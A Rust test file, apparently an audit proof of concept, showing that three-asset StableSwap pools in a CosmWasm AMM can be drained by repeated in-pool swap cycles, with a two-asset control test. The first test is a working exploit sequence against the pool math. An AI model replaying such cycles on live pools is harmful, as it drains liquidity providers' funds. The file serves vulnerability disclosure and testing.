//! GCP-H2: 3-asset StableSwap pools price each swap on a 2-reserve pseudo-invariant
//! (calculate_stableswap_d/y only see [offer_pool, ask_pool] while n_coins = 3), so the
//! pairwise curves are inconsistent and an in-pool swap cycle A->C->B->A extracts LP value.
use std::cell::RefCell;

use cosmwasm_std::{coin, Addr, Decimal};

use amm::fee::{Fee, PoolFee};
use amm::pool_manager::PoolType;
use common_testing::multi_test::stargate_mock::StargateMock;

use crate::tests::suite::TestingSuite;

const DENOMS: [&str; 3] = ["uwhale", "uluna", "uusd"];

fn wallet_total(suite: &mut TestingSuite, who: &Addr) -> u128 {
    let t = RefCell::new(0u128);
    for d in DENOMS {
        suite.query_balance(&who.to_string(), d, |r| {
            *t.borrow_mut() += r.unwrap().amount.u128();
        });
    }
    let v = *t.borrow();
    v
}

fn pool_total(suite: &mut TestingSuite, pid: &str) -> (u128, Vec<u128>) {
    let v = RefCell::new(vec![]);
    suite.query_pools(Some(pid.to_string()), None, None, |r| {
        *v.borrow_mut() = r.unwrap().pools[0]
            .pool_info
            .assets
            .iter()
            .map(|c| c.amount.u128())
            .collect();
    });
    let v = v.into_inner();
    (v.iter().sum(), v)
}

fn swap_get(
    suite: &mut TestingSuite,
    who: &Addr,
    pid: &str,
    offer: &str,
    ask: &str,
    amount: u128,
) -> u128 {
    let out = RefCell::new(0u128);
    suite.swap(
        who,
        ask.to_string(),
        None,
        Some(Decimal::percent(50)),
        None,
        pid.to_string(),
        vec![coin(amount, offer)],
        |r| {
            let res = r.unwrap();
            for e in res.events {
                if e.ty == "wasm" {
                    for at in e.attributes {
                        if at.key == "return_amount" {
                            *out.borrow_mut() = at.value.parse().unwrap();
                        }
                    }
                }
            }
        },
    );
    out.into_inner()
}

/// Sets up a StableSwap pool (amp 10, 0.1% total fee) with 1,000,000,000 of each asset.
fn setup(n_assets: usize) -> (TestingSuite, Addr, String) {
    let mut suite = TestingSuite::default_with_balances(
        vec![
            coin(10_000_000_000u128, "uwhale".to_string()),
            coin(10_000_000_000u128, "uluna".to_string()),
            coin(10_000_000_000u128, "uusd".to_string()),
            coin(10_000_000_000u128, "uom".to_string()),
        ],
        StargateMock::new("uom".to_string(), "8888".to_string()),
    );
    let creator = suite.creator();
    let attacker = suite.senders[1].clone();
    let pool_fees = PoolFee {
        protocol_fee: Fee {
            share: Decimal::from_ratio(5u128, 10_000u128),
        },
        swap_fee: Fee {
            share: Decimal::from_ratio(5u128, 10_000u128),
        },
        burn_fee: Fee {
            share: Decimal::zero(),
        },
        extra_fees: vec![],
    };
    let denoms: Vec<String> = DENOMS[..n_assets].iter().map(|s| s.to_string()).collect();
    suite.instantiate_default().add_one_epoch().create_pool(
        &creator,
        denoms.clone(),
        vec![6u8; n_assets],
        pool_fees,
        PoolType::StableSwap { amp: 10 },
        Some("stable".to_string()),
        vec![coin(1000, "uusd"), coin(8888, "uom")],
        |r| {
            r.unwrap();
        },
    );
    let pid = "o.stable".to_string();
    suite.provide_liquidity(
        &creator,
        pid.clone(),
        None,
        None,
        None,
        None,
        denoms.iter().map(|d| coin(1_000_000_000, d)).collect(),
        |r| {
            r.unwrap();
        },
    );
    (suite, attacker, pid)
}

#[test]
fn scsi_gcp_h2_three_asset_stableswap_cycle_drains_lps() {
    let (mut suite, attacker, pid) = setup(3);
    let (pool_before, _) = pool_total(&mut suite, &pid);
    let before = wallet_total(&mut suite, &attacker);

    // 1. imbalance whale -> luna
    swap_get(&mut suite, &attacker, &pid, "uwhale", "uluna", 600_000_000);
    // 2. 20 cycles whale -> usd -> luna -> whale, each with 400M whale
    let mut first_cycle_out = 0u128;
    for i in 0..20 {
        let c = swap_get(&mut suite, &attacker, &pid, "uwhale", "uusd", 400_000_000);
        let l = swap_get(&mut suite, &attacker, &pid, "uusd", "uluna", c);
        let w = swap_get(&mut suite, &attacker, &pid, "uluna", "uwhale", l);
        if i == 0 {
            first_cycle_out = w;
        }
    }
    let after = wallet_total(&mut suite, &attacker);
    let (pool_after, reserves) = pool_total(&mut suite, &pid);
    let profit = after as i128 - before as i128;
    println!(
        "3-asset: first cycle 400000000 uwhale -> {} uwhale; attacker sum before {} after {} profit {}",
        first_cycle_out, before, after, profit
    );
    println!(
        "3-asset: pool reserve sum before {} after {} (reserves {:?}), LP loss {}",
        pool_before,
        pool_after,
        reserves,
        pool_before as i128 - pool_after as i128
    );
    // a single in-pool cycle returns more than it took
    assert!(first_cycle_out > 400_000_000);
    // attacker nets > 10% of the pool's 3B units; LP reserves fall correspondingly
    assert!(profit > 300_000_000);
    assert!(pool_after + 300_000_000 < pool_before);
}

/// Control: identical 2-asset StableSwap pool (where the 2-reserve math IS the full invariant).
/// The same imbalance + round-trip cycles lose money to fees; LP reserves only grow.
#[test]
fn scsi_gcp_h2_control_two_asset_cycle_unprofitable() {
    let (mut suite, attacker, pid) = setup(2);
    let (pool_before, _) = pool_total(&mut suite, &pid);
    let before = wallet_total(&mut suite, &attacker);
    swap_get(&mut suite, &attacker, &pid, "uwhale", "uluna", 600_000_000);
    let mut first_cycle_out = 0u128;
    for i in 0..20 {
        let l = swap_get(&mut suite, &attacker, &pid, "uwhale", "uluna", 400_000_000);
        let w = swap_get(&mut suite, &attacker, &pid, "uluna", "uwhale", l);
        if i == 0 {
            first_cycle_out = w;
        }
    }
    let after = wallet_total(&mut suite, &attacker);
    let (pool_after, reserves) = pool_total(&mut suite, &pid);
    println!(
        "2-asset control: first cycle 400000000 -> {}; attacker profit {}; pool sum {} -> {} {:?}",
        first_cycle_out,
        after as i128 - before as i128,
        pool_before,
        pool_after,
        reserves
    );
    assert!(first_cycle_out < 400_000_000);
    assert!(after < before);
    assert!(pool_after >= pool_before);
}
